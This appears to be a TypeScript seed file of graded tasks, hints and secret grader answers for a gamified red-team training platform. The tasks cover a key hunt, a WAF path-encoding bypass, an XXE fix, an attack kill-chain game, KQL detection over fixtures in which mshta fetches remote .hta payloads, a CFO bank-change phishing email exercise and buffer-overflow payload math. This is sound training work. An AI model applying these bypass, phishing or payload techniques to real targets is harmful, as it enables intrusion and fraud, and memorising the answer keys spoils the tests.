import type { WorkbenchTaskSeed } from "./types";

/**
 * WORKBENCH_EXTRA — one additional (idx 5) task per workbench, extending each
 * bench from 4 to 5 graded tasks (35 total). Same contract as workbenches.ts:
 * `setup` is public tool config, `check` is the SECRET server-side grader spec.
 * Merged into the seed by slug.
 */
export const WORKBENCH_EXTRA: Record<string, WorkbenchTaskSeed[]> = {
  terminal: [
    {
      id: "TERM-5",
      idx: 5,
      title: "Hunt the Deploy Key",
      brief: "The staging README says the current deploy key — named deploy_key — was copied somewhere deep under /opt/staging/releases. Locate it with a single find command instead of walking directories by hand.",
      setup: {
        scenario: "keyhunt",
        fs: {
          "/home/operator": ["targets.txt"],
          "/home/operator/targets.txt": "10.10.10.23  web-box\n10.10.10.31  dc.trainlab.example\n",
          "/opt/staging": ["releases/", "README"],
          "/opt/staging/README":
            "Staging tree.\nReleases are kept per version. Deploy keys rotate weekly — the current one is named deploy_key and lives somewhere under releases/. Do not commit it.\n",
          "/opt/staging/releases": ["v2.0.9/", "v2.1.3/"],
          "/opt/staging/releases/v2.0.9": ["app.tar.gz", "notes.txt"],
          "/opt/staging/releases/v2.0.9/notes.txt": "v2.0.9 — retired, key revoked.\n",
          "/opt/staging/releases/v2.1.3": ["app.tar.gz", "deploy_key", "deploy.log"],
          "/opt/staging/releases/v2.1.3/deploy.log": "2026-12-18 09:12 push: v2.1.3 to web-box (key auth ok)\n",
          "/opt/staging/releases/v2.1.3/deploy_key":
            "-----BEGIN OPENSSH PRIVATE KEY-----\nTRAINING-KEY (redteamdeck synthetic) b3JlZGVhbWRlY2s=\n-----END OPENSSH PRIVATE KEY-----\n",
        },
        hosts: {},
        http: {},
      },
      check: { type: "shell-cmd", all: ["find"], any: ["deploy_key"] },
      hints: [
        "find takes a starting path and a -name pattern — you know the filename already.",
        "Start from the filesystem root (or /opt/staging) so every release directory is covered.",
        "The shape is: find / -name deploy_key — the shell ignores stderr redirects, they are safe to type.",
      ],
      xp: 115,
    },
  ],

  repeater: [
    {
      id: "REP-5",
      idx: 5,
      title: "Bypass the Edge WAF",
      brief: "The admin stats route lives at /api/shop/admin/stats — but the edge WAF blocks any request whose RAW path contains the substring /admin. The origin router, however, decodes percent-escapes before routing. Reach the admin route and read the internal stats token.",
      setup: {
        request:
          "GET /api/shop/admin/stats HTTP/1.1\nHost: shop.trainlab.example\nCookie: session=eyJ0ZW5hbnQiOiIxMDQxIn0=\nAccept: application/json\n",
      },
      check: { type: "forward-contains", needle: "ASTAT-4f2b" },
      hints: [
        "Send the request as-is first — the 403 body explains exactly what the WAF matches on.",
        "The WAF inspects the raw path bytes; the origin decodes %xx escapes AFTER the edge decision.",
        "Encode one path separator as %2f so the raw path no longer contains the blocked substring — but still routes to admin/stats once decoded.",
      ],
      xp: 130,
    },
  ],

  patcher: [
    {
      id: "PATCH-5",
      idx: 5,
      title: "Kill the XXE",
      brief: "This badge renderer parses user-uploaded SVG (XML) with the default parser — external entities resolve, so a crafted badge can read server files. Disable external entity resolution with an explicit safe parser.",
      setup: {
        file: "badges.py",
        language: "python",
        code:
          'from lxml import etree\n\ndef parse_badge(data):\n    # badge uploads are SVG (XML) — render the shapes server-side\n    return etree.fromstring(data)\n',
        failingTests: ["security: no external entity resolution", "security: explicit safe parser"],
      },
      check: {
        type: "patch",
        tests: [
          { name: "no default parse", mustNot: ["etree.fromstring(data)"] },
          { name: "entities disabled", must: ["resolve_entities=False"] },
          { name: "safe parser passed", must: ["fromstring(data, parser)"] },
        ],
      },
      hints: [
        "lxml resolves external entities unless the parser is told not to — the default is not safe for untrusted XML.",
        "Construct an explicit parser: etree.XMLParser(resolve_entities=False).",
        "Pass that parser as the second argument of fromstring so the default one is never used.",
      ],
      xp: 125,
    },
  ],

  opsec: [
    {
      id: "OPSE-5",
      idx: 5,
      title: "Ghost Protocol",
      brief: "Five phases, one objective, and the tightest noise budget yet: 15. Finish the whole engagement without the SOC ever seeing you.",
      setup: {
        story: "A hardened target with a 24/7 SOC watching every signature feed. Full progress required, minimal footprint.",
        phases: [
          {
            name: "Recon",
            actions: [
              { id: "r1", label: "Full -A sweep of the whole /24", progress: 12, noise: 12 },
              { id: "r2", label: "Certificate transparency + passive DNS only", progress: 15, noise: 0 },
              { id: "r3", label: "Targeted top-100, single host, -T2", progress: 15, noise: 4 },
            ],
          },
          {
            name: "Weaponization",
            actions: [
              { id: "w1", label: "Fresh C2 domains from a domain broker", progress: 20, noise: 0 },
              { id: "w2", label: "Reuse last engagement's burned domains", progress: 14, noise: 6 },
            ],
          },
          {
            name: "Delivery",
            actions: [
              { id: "d1", label: "Spearphish attachment, tracked payload", progress: 20, noise: 8 },
              { id: "d2", label: "Watering-hole on a supplier blog they read", progress: 20, noise: 3 },
            ],
          },
          {
            name: "Exploitation",
            actions: [
              { id: "e1", label: "Public exploit, default settings", progress: 30, noise: 10 },
              { id: "e2", label: "Rewritten exploit, jittered, single try", progress: 30, noise: 3 },
            ],
          },
          {
            name: "Post-exploitation",
            actions: [
              { id: "p1", label: "Memory-resident only, no persistence", progress: 15, noise: 1 },
              { id: "p2", label: "Registry run-key persistence", progress: 15, noise: 6 },
            ],
          },
        ],
      },
      check: { type: "opsec", needProgress: 100, maxNoise: 15 },
      hints: [
        "Every phase must contribute its maximum progress — start by picking the top-progress option each time.",
        "The recon phase's full 15 points are available with ZERO noise — passives and one quiet targeted scan both pay out.",
        "Fresh infrastructure is silent, the supplier blog beats a tracked attachment, and staying in memory is nearly free.",
      ],
      xp: 130,
    },
  ],

  purple: [
    {
      id: "PURP-5",
      idx: 5,
      title: "KQL: The Mail-Client Ladder",
      brief: "The mail client spawned three suspicious children — a rundll32 and two mshta stages. Write a KQL query over DeviceProcessEvents that returns exactly those three rows.",
      setup: {
        mode: "kql",
        table: "DeviceProcessEvents",
        events: [
          { id: 1, FileName: "rundll32.exe", ProcessCommandLine: "rundll32.exe c:\\users\\public\\smuggler.dll,StartW", InitiatingProcessFileName: "outlook.exe" },
          { id: 2, FileName: "rundll32.exe", ProcessCommandLine: "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", InitiatingProcessFileName: "explorer.exe" },
          { id: 3, FileName: "mshta.exe", ProcessCommandLine: "mshta.exe http://cdn.meridian.example/drop.hta", InitiatingProcessFileName: "outlook.exe" },
          { id: 4, FileName: "mshta.exe", ProcessCommandLine: "mshta.exe http://backup-cdn.meridian.example/stage2.hta", InitiatingProcessFileName: "outlook.exe" },
          { id: 5, FileName: "chrome.exe", ProcessCommandLine: "chrome.exe https://mail.meridian.example", InitiatingProcessFileName: "explorer.exe" },
          { id: 6, FileName: "explorer.exe", ProcessCommandLine: "explorer.exe", InitiatingProcessFileName: "winlogon.exe" },
          { id: 7, FileName: "backup.exe", ProcessCommandLine: "backup.exe --nightly", InitiatingProcessFileName: "explorer.exe" },
        ],
      },
      check: { type: "purple-match", mustMatch: [1, 3, 4], mustNotMatch: [2, 5, 6, 7] },
      hints: [
        "All three malicious rows share one property the benign rows never have — look at who launched them.",
        "Filtering on the INITIATING process name alone separates the outlook-spawned ladder from everything else.",
        'The shape: DeviceProcessEvents | where InitiatingProcessFileName == "outlook.exe".',
      ],
      xp: 125,
    },
  ],

  soceng: [
    {
      id: "SOCE-5",
      idx: 5,
      title: "The Vendor Swap",
      brief: "Convince a CFO to open a bank-details change before the payment run. Psych >= 80 (every credibility lever at once) and Spam <= 12 — the strictest gateway yet.",
      setup: {
        scenario: "vendor-bank-change",
        persona: "Alex Fontaine, CFO, deletes anything without a vendor name, immune to generic blasts, cross-checks with the COO",
        fields: ["fromName", "subject", "body", "linkText", "linkUrl"],
        linkChoices: { text: "open the vendor portal remittance note", url: "https://vendor-portal.nordwind.example/remittance" },
        spamWords: ["act now", "congratulations", "click here", "unbelievable", "final warning", "free money"],
      },
      check: { type: "soceng", minPsych: 80, maxSpam: 12 },
      hints: [
        "Eighty needs every lever: authority, urgency, the CFO's first name, a real-length body and a finance-specific context word.",
        "Name a plausible vendor and a concrete invoice number — payroll, invoice, finance and migration are the context words the scorer reads.",
        "No spam phrases, no shouting caps, at most one exclamation mark, a subject under 70 characters — and keep the link text honest about the portal it opens.",
      ],
      xp: 130,
    },
  ],

  binary: [
    {
      id: "BINW-5",
      idx: 5,
      title: "Fill to the Shellcode",
      brief: "Your crash offset is 339 bytes, the jmp-esp address is 4 bytes, and your shellcode is 174 bytes. The vulnerable field accepts exactly 600 bytes and the shellcode must END exactly at byte 600. How many filler bytes go between the address and the shellcode?",
      setup: { tool: "chainmath", offset: 339, addrBytes: 4, shellcode: 174, fieldSize: 600 },
      check: { type: "answer", accepted: ["83"] },
      hints: [
        "The payload layout is: padding to RIP, then the address, then filler, then the shellcode.",
        "Work backwards from the total: the last 174 bytes are shellcode, the 4 before it are the address.",
        "Six hundred minus 339 minus 4 minus 174 is the filler count.",
      ],
      xp: 120,
    },
  ],
};
